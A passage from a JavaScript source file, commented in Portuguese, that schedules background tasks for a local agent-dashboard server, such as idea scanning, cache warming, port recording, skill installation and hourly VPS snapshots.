             sessões e permissões. Medido em 18/10: sem isto a mensagem digitada na VPS levava
             63 s para chegar, porque o PC só a buscava no ciclo normal. */
          if (!cicloCurto({ abertos, vendoAte: vendoDeLaAte, temTerminal: haSessaoNoTerminal, agora, ultimoEnvioEm })) return
          enviando = true
          empurrarLeve().catch(() => {}).finally(() => { enviando = false })
        }, 1000)
        curto.unref()
      }
      /* 26/09, item 8 da Início: a varredura das ideias dele. A primeira olha
         7 dias (pegou 2 ideias que nunca viraram item no ensaio), as seguintes
         24 horas, de hora em hora. Custa ~1 a 2,5s e só lê. Espera 90s para
         não disputar com a subida do painel. */
      /* Depois de varrer, aquece o índice da tela Ideias: sem isso a primeira
         abertura dele esperaria uns 8 segundos. */
      /* CC-1031: em fatias. A síncrona travava o painel por uns 65 s, 90 s depois de cada partida (medido em 08/10). */
      const varrerIdeias = (janelaMs) => import('./ideiasVarredura.mjs').then(async (m) => { await m.varrerSuave({ janelaMs }); await m.indiceSuave() }).catch(() => {})
      setTimeout(() => varrerIdeias(7 * 86400000), 10 * 60_000).unref() // CC-1031: 10 min, e não 90 s, para não disputar CPU com as primeiras telas
      /* CC-585: aquece o cache das ordens do Kanban logo depois de subir, para
         o primeiro toque dele não pagar os ~5 s da primeira leitura do git. */
      setTimeout(() => { try { carregarProjetos(projetosDe(snapshot().jobs, findProjects)) } catch { /* só aquecimento */ } }, 20_000).unref()
      setInterval(() => varrerIdeias(86400000), 3600_000).unref()
      /* 26/09, item 13 da Início: o retrato da VPS estava de 13/08 porque só
         renovava no clique. Decisão dele: renovar sozinho de hora em hora.
         SÓ no modo local (o painel rodando NA VPS, lendo a própria máquina):
         no PC a leitura usa a chave SSH dele, e ali a regra continua sendo
         só sob clique. Custa ~5s e só lê. */
      /* CC-547: o painel do serviço anota a porta em que subiu, e o
         `cc status` lê daqui. Sem isso ele olhava a 8099 e dizia "fora do
         ar" com o painel na 5180. Instância de teste não anota. */
      /* CC-1104: `CC_PAINEL_REAL` é a marca do lançador do Windows (arrancar.ps1). Sem ela, o painel do PC nunca
         instalava skill nem ajudante do repositório. */
      if (process.env.INVOCATION_ID || process.env.CC_VPS_LOCAL === '1' || process.env.CC_PAINEL_REAL === '1') {
        try {
          const dirP = path.join(os.homedir(), '.local', 'share', 'agent-cockpit')
          fs.mkdirSync(dirP, { recursive: true })
          fs.writeFileSync(path.join(dirP, 'porta'), String(server.address().port))
        } catch { /* sem a anotação, o status cai na porta padrão */ }
        /* 02/10: as skills do repositório (a do Nisaba) vão para os três agentes.
           Só o painel de verdade instala: ele roda fora do isolamento das
           sessões, e instância de teste não pode gravar nas pastas reais. */
        import('./skills.mjs').then((S) => {
          const r = S.instalarDoRepositorio()
          if (r.feitos.length) console.log('skills do repositório:', r.feitos.map((f) => `${f.skill}/${f.agente} ${f.acao}`).join(', '))
          const a = S.instalarAgentesDoRepositorio()
          if (a.feitos.length) console.log('ajudantes do repositório:', a.feitos.map((f) => `${f.ajudante} ${f.acao}`).join(', '))
        }).catch(() => { /* sem skills, o painel segue */ })
      }
      if (process.env.CC_VPS_LOCAL === '1') {
        const retratoVps = () => atualizarSnapshot().catch(() => {})
        setTimeout(retratoVps, 120_000).unref()
        setInterval(retratoVps, 3600_000).unref()
      }
      resolve({ server, url: `http://localhost:${server.address().port}` })
    })
    server.listen(port, '127.0.0.1')
  })
}
